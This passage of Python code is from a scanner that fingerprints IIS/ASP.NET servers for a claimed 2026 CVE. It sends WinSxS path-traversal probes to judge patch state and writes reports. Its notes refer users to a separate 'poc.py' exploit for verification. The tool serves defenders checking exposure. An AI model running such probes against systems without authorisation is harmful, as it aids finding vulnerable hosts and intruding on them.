    waf_hits      = 0
    notfound_hits = 0
    all_statuses: list = []

    def _run_tier(entries: list) -> str | None:
        nonlocal patched_hits, active_hits, waf_hits, notfound_hits
        for comp, page, label in entries:
            nonce = "".join(random.choices(string.hexdigits.lower(), k=8))
            sc, body, elapsed_ms = _send_probe(_winsxs_path(comp, page, nonce))
            if sc is None:
                continue
            all_statuses.append(sc)

            if sc == 400:
                if len(body) <= 16 and b"Bad Request" in body:
                    patched_hits += 1
                    evidence.append(f"T10 [{label}] → HTTP 400 bare — patch confirmed")
                    if patched_hits >= 2:
                        return "PATCHED"
                else:
                    waf_hits += 1
                    if waf_hits <= 3:
                        evidence.append(
                            f"T10 [{label}] → HTTP 400 ({len(body)}B) — {_who_sent_400(body)}")

            elif sc == 403:
                waf_hits += 1
                if waf_hits <= 3:
                    evidence.append(f"T10 [{label}] → HTTP 403 — WAF/ACL blocking traversal")

            elif sc in (200, 500):
                if canary_status == sc and sc == 200:
                    notfound_hits += 1
                    evidence.append(
                        f"T10 [{label}] → HTTP {sc} (matches canary — catch-all?)")
                else:
                    active_hits += 1
                    if sc == 500 and elapsed_ms >= 300:
                        evidence.append(
                            f"T10 [{label}] → HTTP 500 ({elapsed_ms}ms) — "
                            "page compiled (traversal ACTIVE, C# lang mismatch)")
                    elif sc == 200:
                        body_txt = body.decode("utf-8", errors="replace")[:200]
                        asp = (" — ASP.NET page served"
                               if re.search(r"<html|__VIEWSTATE|asp\.net",
                                            body_txt, re.IGNORECASE) else "")
                        evidence.append(
                            f"T10 [{label}] → HTTP 200 ({elapsed_ms}ms){asp} — "
                            "WinSxS traversal RESOLVED (NOT patched)")
                    else:
                        evidence.append(
                            f"T10 [{label}] → HTTP {sc} ({elapsed_ms}ms) — traversal active")
                    return "ACTIVE"

            elif sc == 404:
                notfound_hits += 1
        return None

    verdict = _run_tier(probe_list_a)
    if verdict not in ("PATCHED", "ACTIVE") and probe_list_b:
        v2 = _run_tier(probe_list_b)
        if v2:
            verdict = v2

    # ── Classify ─────────────────────────────────────────────────────────────
    total = len(all_statuses)
    if patched_hits >= 1:
        return ("PATCHED",
                f"WinSxS traversal → {patched_hits}/{total} returned HTTP 400 bare",
                evidence)
    if active_hits >= 1:
        return ("ACTIVE",
                f"WinSxS traversal → {active_hits}/{total} resolved (traversal ACTIVE — NOT patched)",
                evidence)
    if waf_hits >= 2:
        if waf_hits > 3:
            evidence.append(f"T10 … and {waf_hits - 3} more paths — same WAF block")
        return ("WAF_BLOCKED",
                f"WinSxS traversal → {waf_hits}/{total} blocked (403/large 400) — WAF filters traversal",
                evidence)
    if (canary_status is not None and all_statuses
            and all(s == canary_status for s in all_statuses)):
        return ("CATCHALL",
                f"WinSxS traversal → all {total} paths return HTTP {canary_status} incl. canary — catch-all",
                evidence)
    if total > 0 and all(s == 404 for s in all_statuses):
        return ("NOT_FOUND",
                f"WinSxS traversal → all {total} paths 404 (IIS accepted — NOT patched, no matching component)",
                evidence)
    if not all_statuses:
        return ("UNKNOWN", "WinSxS traversal — all probes failed (network/TLS)", evidence)
    return ("UNKNOWN", f"WinSxS traversal — inconclusive ({total} probes)", evidence)


# ─── Main check ───────────────────────────────────────────────────────────────

def check_url(url: str, timeout: int = 10, retries: int = 2,
              deep: bool = True, patch_probe: bool = True,
              winsxs_probe: bool = True,
              winsxs_extra: list | None = None) -> dict:
    result = {
        "url"            : url,
        "confidence"     : "UNKNOWN",
        "risk"           : "UNKNOWN",
        "http_status"    : None,
        "final_url"      : url,
        "iis"            : False,
        "iis_version"    : None,
        "aspnet"         : False,
        "aspnet_version" : None,
        "signals"        : [],
        "in_affected_range" : None,
        "eol_version"    : False,
        "build_patch_state" : None,  # PATCHED|UNPATCHED|EOL_NO_PATCH|NET35_MANUAL|UNKNOWN
        "compromised"    : False,
        "patch_status"   : None,     # PATCHED|WAF_BLOCKED|NOT_DETECTED|UNKNOWN
        "patch_detail"   : "",
        "winsxs_status"  : None,     # PATCHED|ACTIVE|WAF_BLOCKED|NOT_FOUND|CATCHALL|UNKNOWN
        "winsxs_detail"  : "",
        "note"           : "",
        "error"          : "",
        "elapsed_ms"     : 0,
        "legacy_tls"     : False,
    }

    t0 = time.monotonic()
    resp, err = _probe(url, timeout, retries)
    result["elapsed_ms"] = int((time.monotonic() - t0) * 1000)

    if resp is None:
        result["error"] = err
        result["note"]  = err
        return result

    result["http_status"] = resp.status_code
    result["final_url"]   = resp.url
    hdrs = {k.lower(): v for k, v in resp.headers.items()}

    body_early = ""
    try:
        body_early = resp.text[:8192]
    except Exception:
        pass

    # ── 0. Compromise markers ─────────────────────────────────────────────────
    for hdr_key, hdr_label in _NEMESIIS_HDR_MARKERS:
        if hdr_key in hdrs:
            result["compromised"] = True
            result["signals"].append(
                f"{hdr_key.title()}: {hdrs[hdr_key]!r}  ← {hdr_label}")
    _body_low = body_early.lower()
    for marker, label in _NEMESIIS_BODY_MARKERS:
        if marker in _body_low:
            result["compromised"] = True
            result["signals"].append(f"Body: {label}")

    # ── 1. IIS detection ─────────────────────────────────────────────────────
    server_hdr = hdrs.get("server", "")
    m = _IIS_RE.search(server_hdr)
    if m:
        result["iis"] = True
        if m.group(2):
            result["iis_version"] = m.group(2)
        result["signals"].append(f"Server: {server_hdr.strip()}")

    # ── 2. ASP.NET header signals ─────────────────────────────────────────────
    xav = hdrs.get("x-aspnet-version", "").strip()
    if xav:
        result["aspnet"] = True
        result["aspnet_version"] = xav
        result["signals"].append(f"X-AspNet-Version: {xav}")

    powered = hdrs.get("x-powered-by", "").strip()
    if "asp.net" in powered.lower():
        result["aspnet"] = True
        result["signals"].append(f"X-Powered-By: {powered}")

    mvc = hdrs.get("x-aspnetmvc-version", "").strip()
    if mvc:
        result["aspnet"] = True
        if not result["aspnet_version"]:
            result["aspnet_version"] = f"MVC {mvc}"
        result["signals"].append(f"X-AspNetMvc-Version: {mvc}")

    # ── 3. Secondary signals ──────────────────────────────────────────────────
    set_cookie = hdrs.get("set-cookie", "")
    if "asp.net_sessionid" in set_cookie.lower():
        result["aspnet"] = True
        result["signals"].append("Cookie: ASP.NET_SessionId (Classic ASP.NET session)")
    if ".aspxauth" in set_cookie.lower():
        result["aspnet"] = True
        result["signals"].append("Cookie: .ASPXAUTH (Forms Authentication)")
        # CVE-2026-105519: separate IIS Forms Auth bypass (Huntress 2026-12-10 update #6)
        # Requires separate Windows out-of-band update — NOT covered by Dec 8 .NET patch.
        result["signals"].append(
            "⚠ CVE-2026-105519: Forms Auth detected — apply separate Windows "
            "out-of-band update & rotate ASP.NET machineKey (machineKey theft observed in-wild)"
        )

    if body_early and _VIEWSTATE.search(body_early):
        result["aspnet"] = True
        result["signals"].append("Body: __VIEWSTATE (ASP.NET WebForms)")
        if not result["iis"]:
            result["iis"] = True
            result["signals"].append("IIS inferred from WebForms presence")

    ms_headers = [k for k in hdrs if k.startswith("x-ms-")]
    if ms_headers and not result["iis"]:
        result["signals"].append(f"X-MS-* headers: {', '.join(ms_headers[:3])}")

    # ── 4. Deep fingerprint ───────────────────────────────────────────────────
    if deep and result["iis"] and not result["aspnet_version"]:
        deep_ver, deep_evidence = _deep_fingerprint(url, timeout, retries)
        if deep_evidence:
            result["signals"].extend(deep_evidence)
        if deep_ver:
            result["aspnet_version"] = deep_ver
            result["aspnet"] = True

    # ── 5. Version classification ─────────────────────────────────────────────
    if result["aspnet_version"]:
        affected, eol = _is_in_affected_range(result["aspnet_version"])
        result["in_affected_range"] = affected
        result["eol_version"]       = eol
        # Exact build patch state from FIXED_BUILDS
        bps = _classify_build(result["aspnet_version"])
        result["build_patch_state"] = bps
        if bps == "PATCHED":
            result["signals"].append(
                f"Build {result['aspnet_version']} ≥ MSRC fixed build "
                f"→ Dec 8 2026 patch IS installed (version-based)")
        elif bps == "UNPATCHED":
            result["signals"].append(
                f"Build {result['aspnet_version']} < MSRC fixed build "
                f"→ Dec 8 2026 patch NOT installed ⚠")
        elif bps == "EOL_NO_PATCH":
            result["signals"].append(
                f"Build {result['aspnet_version']} is EOL — NO official patch available")
        elif bps == "NET35_MANUAL":
            result["signals"].append(
                f"Build {result['aspnet_version']} (.NET 3.5) — "
                "patch threshold varies by Windows version; verify server-side")

    # ── 6. Confidence classification ─────────────────────────────────────────
    if result["compromised"]:
        result["confidence"] = "COMPROMISED"
        result["risk"]       = "COMPROMISED"
        result["note"] = (
            "ACTIVE EXPLOITATION CONFIRMED. NemesIIS PoC marker in HTTP response. "
            "Isolate immediately, preserve IIS logs, begin incident response. "
            "Report to SL-CERT incidents@cert.gov.lk NOW."
        )

    elif result["iis"] and result["aspnet"]:
        result["risk"] = "HIGH"
        bps = result.get("build_patch_state")

        if result["aspnet_version"]:
            conf = "CONFIRMED"
            if bps == "PATCHED":
                conf = "CONFIRMED_PATCHED"
            result["confidence"] = conf

            affected, eol = result["in_affected_range"], result["eol_version"]
            if eol:
                result["note"] = (
                    f"ASP.NET {result['aspnet_version']} — EOL, NO official patch. "
                    "Upgrade .NET Framework or isolate/decommission the server."
                )
            elif affected is True and bps == "UNPATCHED":
                result["note"] = (
                    f"ASP.NET {result['aspnet_version']} — AFFECTED range, patch NOT installed. "
                    "Apply December 8 2026 KB immediately and reboot."
                )
            elif affected is True and bps == "PATCHED":
                result["note"] = (
                    f"ASP.NET {result['aspnet_version']} — patch installed (build-verified). "
                    "Confirm server was rebooted after patching."
                )
            elif affected is True:
                result["note"] = (
                    f"ASP.NET {result['aspnet_version']} — AFFECTED range. "
                    "Verify December 8 2026 patch is installed and server rebooted."
                )
            else:
                result["note"] = (
                    f"ASP.NET {result['aspnet_version']} — cross-check affected range manually."
                )

        elif any("ASP.NET_Session" in s or ".ASPXAUTH" in s or "WebForms" in s
                 for s in result["signals"]):
            result["confidence"] = "POSSIBLE"
            result["note"] = (
                "IIS + secondary ASP.NET signals (cookie/body). "
                "Headers suppressed — manual version verification required."
            )
        else:
            result["confidence"] = "LIKELY"
            result["note"] = (
                "IIS + ASP.NET headers confirmed, version not disclosed. "
                "Manual server-side patch verification required."
            )

    elif result["iis"] and not result["aspnet"]:
        result["confidence"] = "IIS_ONLY"
        result["risk"]       = "LOW"
        iis_ver = f"IIS/{result['iis_version']}" if result["iis_version"] else "IIS"
        result["note"] = (
            f"{iis_ver} detected, no ASP.NET indicators visible. "
            "May still run Classic ASP.NET with all version headers suppressed."
        )

    else:
        result["confidence"] = "NOT_IIS"
        result["risk"]       = "SAFE"
        result["note"]       = f"Server: '{server_hdr or 'not disclosed'}'"

    # ── 7. Patch probe (T7) ───────────────────────────────────────────────────
    if patch_probe and result["iis"] and result["aspnet"] and not result["compromised"]:
        ps, pd = _patch_probe(url, timeout)
        result["patch_status"] = ps
        result["patch_detail"] = pd

        if ps == "PATCHED":
            result["signals"].append(
                f"T7 Patch probe → {pd} — Dec 8 2026 patch APPLIED")
            if not result["confidence"].endswith("_PATCHED"):
                result["confidence"] = result["confidence"] + "_PATCHED"
            result["note"] += " | T7 patch probe: PATCHED — confirm server reboot completed."

        elif ps == "WAF_BLOCKED":
            result["signals"].append(
                f"T7 Patch probe → {pd}")
            result["note"] += " | T7 patch probe blocked (WAF/http.sys) — patch status inconclusive; verify server-side."

        elif ps == "NOT_DETECTED":
            result["signals"].append(
                f"T7 Patch probe → {pd} ⚠")
            result["note"] += (
                f" | T7 patch probe NOT DETECTED — verify: "
                f"python3 poc.py --target {url}"
            )

    # ── 8. WinSxS traversal probe (T10) ──────────────────────────────────────
    if winsxs_probe and result["http_status"] and not result["compromised"]:
        ws, wd, wev = _winsxs_probe(url, timeout, extra_probes=winsxs_extra)
        result["winsxs_status"] = ws
        result["winsxs_detail"] = wd
        result["signals"].extend(wev)

        if ws == "PATCHED":
            # T10 confirms patch — override T7 if T7 said WAF_BLOCKED/inconclusive
            if result["patch_status"] in (None, "WAF_BLOCKED", "UNKNOWN"):
                result["patch_status"] = "PATCHED"
                result["patch_detail"] = wd
            if not result["confidence"].endswith("_PATCHED"):
                result["confidence"] = result["confidence"] + "_PATCHED"
            result["note"] += " | T10 WinSxS traversal: PATCHED (IIS-level rejection confirmed)."

        elif ws == "ACTIVE":
            # T10 confirms traversal works — server is definitely NOT patched
            # Override T7 PATCHED only if T7 itself wasn't the definitive signal
            # (T7 PATCHED + T10 ACTIVE = conflicting; flag both for human review)
            if result["patch_status"] in (None, "WAF_BLOCKED", "NOT_DETECTED", "UNKNOWN"):
                result["patch_status"] = "NOT_DETECTED"
                result["patch_detail"] = wd
            result["note"] += (
                f" | T10 WinSxS traversal ACTIVE — server processes WinSxS paths "
                f"(NOT patched). Verify: python3 poc.py --target {url}"
            )

        elif ws == "WAF_BLOCKED":
            if result["patch_status"] in (None, "UNKNOWN"):
                result["patch_status"] = "WAF_BLOCKED"
                result["patch_detail"] = wd
            result["note"] += " | T10 WinSxS traversal: WAF blocking traversal paths."

        elif ws == "NOT_FOUND":
            # 404 on all probes = IIS passed the request to ASP.NET = NOT patched
            if result["patch_status"] in (None, "UNKNOWN"):
                result["patch_status"] = "NOT_DETECTED"
                result["patch_detail"] = wd
            result["note"] += (
                " | T10 WinSxS traversal: IIS accepted paths (not patched) "
                "but no matching component on this server."
            )

        elif ws == "CATCHALL":
            result["note"] += " | T10 WinSxS traversal: catch-all response (inconclusive)."

    return result


# ─── Parallel scanner ─────────────────────────────────────────────────────────

def scan_all(urls: list, timeout: int, retries: int, threads: int,
             progress_lock: Lock, no_color: bool,
             deep: bool = True, patch_probe: bool = True,
             winsxs_probe: bool = True,
             winsxs_extra: list | None = None) -> list:
    results      = [None] * len(urls)
    done_counter = [0]

    def worker(idx_url):
        idx, url = idx_url
        r = check_url(url, timeout=timeout, retries=retries,
                      deep=deep, patch_probe=patch_probe,
                      winsxs_probe=winsxs_probe, winsxs_extra=winsxs_extra)
        with progress_lock:
            done_counter[0] += 1
            done  = done_counter[0]
            total = len(urls)
            bar_w = 30
            filled = int(bar_w * done / total)
            bar = "█" * filled + "░" * (bar_w - filled)
            cy  = "" if no_color else CYAN
            rst = "" if no_color else RESET
            print(
                f"\r{cy}[{bar}] {done}/{total}  {url[:55]:<55}{rst}",
                end="", file=sys.stderr, flush=True,
            )
        return idx, r

    with ThreadPoolExecutor(max_workers=threads) as pool:
        for idx, r in pool.map(worker, enumerate(urls)):
            results[idx] = r

    print("\r" + " " * 90, end="\r", file=sys.stderr, flush=True)
    return results


# ─── CLI output ───────────────────────────────────────────────────────────────

def _c(text, colour, no_color):
    return text if no_color else f"{colour}{text}{RESET}"


def print_result(r: dict, no_color: bool) -> None:
    risk_colour = {
        "COMPROMISED": RED,
        "HIGH": RED, "LOW": YELLOW, "SAFE": GREEN, "UNKNOWN": CYAN,
    }.get(r["risk"], CYAN)
    icon = {
        "COMPROMISED": "[☠]",
        "HIGH": "[!]", "LOW": "[~]", "SAFE": "[✓]", "UNKNOWN": "[?]",
    }.get(r["risk"], "[?]")

    bld = "" if no_color else BOLD
    dm  = "" if no_color else DIM
    rst = "" if no_color else RESET

    cached_tag = f" {_c('[cached]', DIM, no_color)}" if r.get("_cached") else ""
    print(f"{_c(icon, risk_colour, no_color)} {_c(r['url'], bld, no_color)}{cached_tag}")
    label = CONFIDENCE_LABEL.get(r["confidence"], r["confidence"])
    print(f"    Risk       : {_c(label, risk_colour, no_color)}")

    if r["http_status"]:
        print(f"    HTTP       : {r['http_status']}")
    if r["final_url"] != r["url"]:
        print(f"    Final URL  : {dm}{r['final_url']}{rst}")
    if r["iis_version"]:
        print(f"    IIS        : {r['iis_version']}")
    elif r["iis"]:
        print(f"    IIS        : detected (version hidden)")

    if r["aspnet_version"]:
        ver = r["aspnet_version"]
        bps = r.get("build_patch_state", "")
        eol = r.get("eol_version", False)
        if eol:
            flag = _c(" ← EOL — NO patch available!", RED, no_color)
        elif bps == "PATCHED":
            flag = _c(" ← build-verified PATCHED", GREEN, no_color)
        elif bps == "UNPATCHED":
            flag = _c(" ← build-verified UNPATCHED ⚠", RED, no_color)
        elif r.get("in_affected_range"):
            flag = _c(" ← AFFECTED range", RED, no_color)
        else:
            flag = ""
        print(f"    ASP.NET    : {ver}{flag}")
    elif r["aspnet"]:
        print(f"    ASP.NET    : detected (version hidden)")

    for sig in r["signals"]:
        print(f"    Signal     : {dm}{sig}{rst}")

    ps = r.get("patch_status")
    pd = r.get("patch_detail", "")
    if ps == "PATCHED":
        gr = "" if no_color else GREEN
        print(f"    Patch      : {gr}PATCHED — Dec 8 2026 fix confirmed{rst}")
        if pd:
            print(f"    Patch      : {gr}  ↳ {pd}{rst}")
    elif ps == "WAF_BLOCKED":
        yl = "" if no_color else YELLOW
        print(f"    Patch      : {yl}WAF BLOCKED — {pd}{rst}")
        print(f"    Patch      : {yl}  ↳ WAF ≠ patch — apply Dec 8 KB and verify server-side{rst}")
    elif ps == "NOT_DETECTED":
        rd = "" if no_color else RED
        print(f"    Patch      : {rd}NOT DETECTED — {pd}{rst}")
        print(f"    Patch      : {rd}  ↳ Verify: python3 poc.py --target {r['url']}{rst}")
    elif ps == "UNKNOWN" and r["risk"] == "HIGH":
        cy = "" if no_color else CYAN
        print(f"    Patch      : {cy}UNKNOWN — verify server-side{rst}")

    if r["note"] and not r["error"]:
        for part in r["note"].split(" | "):
            part = part.strip()
            if part:
                print(f"    Note       : {dm}{part}{rst}")
    if r["error"]:
        print(f"    Error      : {_c(r['error'], YELLOW, no_color)}")
    print(f"    Latency    : {r['elapsed_ms']} ms")
    print()


# ─── CSV / JSON writers ───────────────────────────────────────────────────────

def write_csv(results: list, path: str) -> None:
    fields = [
        "url", "risk", "confidence", "patch_status", "patch_detail",
        "winsxs_status", "winsxs_detail",
        "build_patch_state", "http_status", "final_url",
        "iis", "iis_version", "aspnet", "aspnet_version",
        "in_affected_range", "eol_version", "compromised",
        "signals", "note", "error", "elapsed_ms",
    ]
    with open(path, "w", newline="", encoding="utf-8") as fh:
        w = csv.DictWriter(fh, fieldnames=fields)
        w.writeheader()
        for r in results:
            row = dict(r)
            row["signals"] = " | ".join(r["signals"])
            w.writerow({k: row.get(k, "") for k in fields})


def write_json(results: list, path: str) -> None:
    out = {
        "tool"      : f"NemesIIS Passive Detection Tool v{VERSION}",
        "developer" : DEVELOPER,
        
        "cve"       : CVE_ID,
        "scanned"   : datetime.now(timezone.utc).isoformat(),
        "results"   : results,
    }
    with open(path, "w", encoding="utf-8") as fh:
        json.dump(out, fh, indent=2, default=str)


# ─── HTML report ─────────────────────────────────────────────────────────────

def write_html(results: list, path: str, scan_time: str, elapsed: float) -> None:
    counts = {"COMPROMISED": 0, "HIGH": 0, "LOW": 0, "SAFE": 0, "UNKNOWN": 0}
    patch_counts = {"PATCHED": 0, "UNPATCHED_BUILD": 0, "WAF_BLOCKED": 0,
                    "NOT_DETECTED": 0, "UNKNOWN": 0}

    for r in results:
        counts[r["risk"]] = counts.get(r["risk"], 0) + 1
        ps  = r.get("patch_status") or ""
        bps = r.get("build_patch_state") or ""
        if ps:
            patch_counts[ps] = patch_counts.get(ps, 0) + 1
        if bps == "UNPATCHED":
            patch_counts["UNPATCHED_BUILD"] = patch_counts.get("UNPATCHED_BUILD", 0) + 1

    # Sort: COMPROMISED → HIGH → LOW → SAFE → UNKNOWN
    _order = {"COMPROMISED": 0, "HIGH": 1, "LOW": 2, "SAFE": 3, "UNKNOWN": 4}
    sorted_results = sorted(results, key=lambda x: _order.get(x["risk"], 5))

    def _ps_badge(r):
        ps  = r.get("patch_status") or ""
        bps = r.get("build_patch_state") or ""
        ws  = r.get("winsxs_status") or ""
        if ps == "PATCHED" or bps == "PATCHED":
            suffix = " (T10)" if ws == "PATCHED" and ps != "PATCHED" else ""
            return f'<span class="ps-patched">✓ PATCHED{suffix}</span>'
        if bps == "UNPATCHED":
            return '<span class="ps-unpatched">✗ UNPATCHED</span>'
        if bps == "EOL_NO_PATCH":
            return '<span class="ps-eol">⚠ EOL — no patch</span>'
        if ws == "ACTIVE":
            return '<span class="ps-notdet">✗ WinSxS ACTIVE (T10)</span>'
        if ws == "NOT_FOUND":
            return '<span class="ps-notdet">✗ NOT PATCHED (T10 404)</span>'
        if ps == "WAF_BLOCKED" or ws == "WAF_BLOCKED":
            return '<span class="ps-waf">~ WAF BLOCKED</span>'
        if ps == "NOT_DETECTED":
            return '<span class="ps-notdet">✗ NOT DETECTED</span>'
        if bps == "NET35_MANUAL":
            return '<span class="ps-manual">? .NET 3.5 — verify</span>'
        return '<span class="ps-unk">? UNKNOWN</span>'

    def _risk_badge(r):
        risk = r["risk"]
        label = CONFIDENCE_LABEL.get(r["confidence"], r["confidence"])
        cls = {
            "COMPROMISED": "risk-comp",
            "HIGH": "risk-high",
            "LOW": "risk-low",
            "SAFE": "risk-safe",
        }.get(risk, "risk-unk")
        return f'<span class="{cls}">{label}</span>'

    rows = []
    for r in sorted_results:
        ver   = r.get("aspnet_version") or ("Yes" if r["aspnet"] else "—")
        iisv  = r.get("iis_version") or ("Yes" if r["iis"] else "—")
        sigs  = "<br>".join(r["signals"]) if r["signals"] else "—"
        notes = ""
        for part in (r["note"] or r["error"] or "").split(" | "):
            pt = part.strip()
            if pt:
                notes += f"<div>{pt}</div>"
        notes = notes or "—"
        rows.append(f"""
      <tr>
        <td class="td-url">{r['url']}</td>
        <td>{_risk_badge(r)}</td>
        <td>{r.get('http_status') or '—'}</td>
        <td>{iisv}</td>
        <td>{ver}</td>
        <td>{_ps_badge(r)}</td>
        <td class="td-sig">{sigs}</td>
        <td class="td-note">{notes}</td>
        <td>{r['elapsed_ms']} ms</td>
      </tr>""")

    # Executive summary bullets
    exec_bullets = []
    comp = counts["COMPROMISED"]
    high = counts["HIGH"]
    if comp:
        exec_bullets.append(
            f'<li class="eb-crit">⚠ <strong>{comp} site(s) ACTIVELY COMPROMISED</strong> — '
            f'NemesIIS PoC marker detected in HTTP response. Begin incident response immediately.</li>')
    if high:
        exec_bullets.append(
            f'<li class="eb-high">! <strong>{high} site(s) HIGH RISK</strong> — '
            f'IIS + Classic ASP.NET confirmed. Vulnerable technology stack detected.</li>')
    nd = patch_counts.get("NOT_DETECTED", 0) + patch_counts.get("UNPATCHED_BUILD", 0)
    if nd:
        exec_bullets.append(
            f'<li class="eb-high">! <strong>{nd} site(s) confirmed UNPATCHED</strong> — '
            f'server processes exploit-shaped requests without rejection.</li>')
    if patch_counts.get("WAF_BLOCKED", 0):
        exec_bullets.append(
            f'<li class="eb-warn">~ <strong>{patch_counts["WAF_BLOCKED"]} site(s) WAF-protected but potentially unpatched</strong> — '
            f'apply Dec 8 2026 KB regardless of WAF presence.</li>')
    if counts["SAFE"]:
        exec_bullets.append(
            f'<li class="eb-safe">✓ <strong>{counts["SAFE"]} site(s) NOT AFFECTED</strong> — '
            f'not running IIS / Classic ASP.NET.</li>')
    exec_html = "<ul>" + "".join(exec_bullets) + "</ul>" if exec_bullets else "<p>No significant findings.</p>"

    html = f"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>NemesIIS Detection Report — {CVE_ID}</title>
<style>
*{{box-sizing:border-box;margin:0;padding:0}}
body{{font-family:'Segoe UI',Arial,sans-serif;background:#0d1117;color:#c9d1d9;padding:0}}
a{{color:#58a6ff;text-decoration:none}}
/* ── Layout ── */
.page-header{{background:linear-gradient(135deg,#161b22 0%,#1f2937 100%);
              border-bottom:1px solid #30363d;padding:24px 32px}}
.page-header h1{{font-size:1.5rem;color:#e6edf3;font-weight:700}}
.page-header .sub{{color:#8b949e;font-size:.85rem;margin-top:4px}}
.content{{padding:24px 32px}}
/* ── Summary cards ── */
.cards{{display:flex;gap:12px;flex-wrap:wrap;margin-bottom:24px}}
.card{{background:#161b22;border:1px solid #30363d;border-radius:8px;
       padding:16px 20px;min-width:130px;text-align:center}}
.card .num{{font-size:2.2rem;font-weight:700;line-height:1}}
.card .lbl{{font-size:.75rem;color:#8b949e;margin-top:6px}}
.c-comp{{color:#ff7b72}}.c-high{{color:#f85149}}.c-low{{color:#e3b341}}
.c-safe{{color:#3fb950}}.c-unk{{color:#6e7681}}
/* ── Executive summary ── */
.exec-box{{background:#161b22;border:1px solid #30363d;border-left:4px solid #f85149;
           border-radius:8px;padding:20px 24px;margin-bottom:24px}}
.exec-box h2{{font-size:1rem;color:#e6edf3;margin-bottom:12px}}
.exec-box ul{{list-style:none;padding:0}}
.exec-box li{{padding:5px 0;font-size:.88rem;border-bottom:1px solid #21262d}}
.exec-box li:last-child{{border:none}}
.eb-crit{{color:#ff7b72}}.eb-high{{color:#f85149}}
.eb-warn{{color:#e3b341}}.eb-safe{{color:#3fb950}}
/* ── Patch summary ── */
.patch-box{{background:#161b22;border:1px solid #30363d;border-radius:8px;
            padding:16px 24px;margin-bottom:24px;display:flex;gap:24px;flex-wrap:wrap}}
.patch-box h2{{width:100%;font-size:.95rem;color:#8b949e;margin-bottom:4px}}
.ps-item{{font-size:.85rem}}
.ps-item .num{{font-weight:700;font-size:1.2rem}}
/* ── Table ── */
.tbl-wrap{{overflow-x:auto}}
table{{width:100%;border-collapse:collapse;font-size:.82rem;white-space:nowrap}}
th{{background:#161b22;color:#8b949e;padding:8px 12px;text-align:left;
    position:sticky;top:0;border-bottom:2px solid #30363d;font-weight:600}}
td{{padding:7px 12px;border-bottom:1px solid #21262d;vertical-align:top;white-space:normal}}
tr:hover td{{background:#161b22}}
.td-url{{font-family:'Cascadia Code','Consolas',monospace;font-size:.78rem;
          max-width:260px;word-break:break-all;white-space:normal}}
.td-sig,.td-note{{font-size:.75rem;color:#8b949e;max-width:280px;white-space:normal}}
/* ── Risk badges ── */
.risk-comp{{background:#490202;color:#ff7b72;border:1px solid #f85149;
            padding:2px 8px;border-radius:4px;font-size:.72rem;font-weight:700}}
.risk-high{{background:#3d1c1c;color:#f85149;padding:2px 8px;border-radius:4px;
            font-size:.72rem;font-weight:700}}
.risk-low{{background:#3d2f10;color:#e3b341;padding:2px 8px;border-radius:4px;font-size:.72rem}}
.risk-safe{{background:#0d2117;color:#3fb950;padding:2px 8px;border-radius:4px;font-size:.72rem}}
.risk-unk{{background:#21262d;color:#8b949e;padding:2px 8px;border-radius:4px;font-size:.72rem}}
/* ── Patch status badges ── */
.ps-patched{{color:#3fb950;font-weight:700}}
.ps-unpatched{{color:#f85149;font-weight:700}}
.ps-eol{{color:#ff7b72;font-weight:700}}
.ps-waf{{color:#e3b341}}
.ps-notdet{{color:#f85149;font-weight:700}}
.ps-manual{{color:#8b949e}}
.ps-unk{{color:#6e7681}}
/* ── Methodology ── */
.method-box{{background:#161b22;border:1px solid #30363d;border-radius:8px;
             padding:16px 24px;margin-top:24px;font-size:.8rem;color:#8b949e}}
.method-box h2{{font-size:.9rem;color:#c9d1d9;margin-bottom:8px}}
.method-box ul{{margin-left:16px;line-height:1.8}}
/* ── Footer ── */
.footer{{border-top:1px solid #21262d;padding:16px 32px;font-size:.75rem;color:#6e7681;
         margin-top:24px}}
</style>
</head>
<body>

<div class="page-header">
  <h1>NemesIIS Passive Detection Report</h1>
  <div class="sub">
    CVE: <strong style="color:#e6edf3">{CVE_ID}</strong> &nbsp;|&nbsp;
    CVSS: <strong style="color:#f85149">9.8 Critical</strong> &nbsp;|&nbsp;
    CISA KEV &nbsp;|&nbsp; EPSS 0.99 &nbsp;|&nbsp;
    Scanned: <strong style="color:#e6edf3">{scan_time}</strong> &nbsp;|&nbsp;
    Duration: <strong style="color:#e6edf3">{elapsed:.1f}s</strong> &nbsp;|&nbsp;
    Targets: <strong style="color:#e6edf3">{len(results)}</strong> &nbsp;|&nbsp;
    Tool: NemesIIS v{VERSION} by {DEVELOPER}
  </div>
</div>

<div class="content">

<!-- Summary cards -->
<div class="cards">
  <div class="card"><div class="num c-comp">{counts['COMPROMISED']}</div>
    <div class="lbl">☠ COMPROMISED</div></div>
  <div class="card"><div class="num c-high">{counts['HIGH']}</div>
    <div class="lbl">! HIGH RISK</div></div>
  <div class="card"><div class="num c-low">{counts['LOW']}</div>
    <div class="lbl">~ LOW (IIS only)</div></div>
  <div class="card"><div class="num c-safe">{counts['SAFE']}</div>
    <div class="lbl">✓ NOT AFFECTED</div></div>
  <div class="card"><div class="num c-unk">{counts['UNKNOWN']}</div>
    <div class="lbl">? UNKNOWN</div></div>
</div>

<!-- Executive summary -->
<div class="exec-box">
  <h2>Executive Summary</h2>
  {exec_html}
</div>

<!-- Patch status breakdown -->
<div class="patch-box">
  <h2>Patch Status Breakdown (HIGH-risk ASP.NET sites)</h2>
  <div class="ps-item"><div class="num" style="color:#3fb950">{patch_counts.get('PATCHED',0)}</div>
    <div>PATCHED (probe)</div></div>
  <div class="ps-item"><div class="num" style="color:#f85149">{patch_counts.get('UNPATCHED_BUILD',0)}</div>
    <div>UNPATCHED (build-verified)</div></div>
  <div class="ps-item"><div class="num" style="color:#f85149">{patch_counts.get('NOT_DETECTED',0)}</div>
    <div>NOT DETECTED (probe)</div></div>
  <div class="ps-item"><div class="num" style="color:#e3b341">{patch_counts.get('WAF_BLOCKED',0)}</div>
    <div>WAF BLOCKED</div></div>
  <div class="ps-item"><div class="num" style="color:#6e7681">{patch_counts.get('UNKNOWN',0)}</div>
    <div>UNKNOWN</div></div>
</div>

<!-- Results table -->
<div class="tbl-wrap">
<table>
  <thead>
    <tr>
      <th>Target URL</th>
      <th>Risk / Confidence</th>
      <th>HTTP</th>
      <th>IIS Version</th>
      <th>ASP.NET Version</th>
      <th>Patch Status</th>
      <th>Detection Signals</th>
      <th>Notes</th>
      <th>Latency</th>
    </tr>
  </thead>
  <tbody>
    {''.join(rows)}
  </tbody>
</table>
</div>

<!-- Methodology -->
<div class="method-box">
  <h2>Methodology — Passive Detection Only</h2>
  <ul>
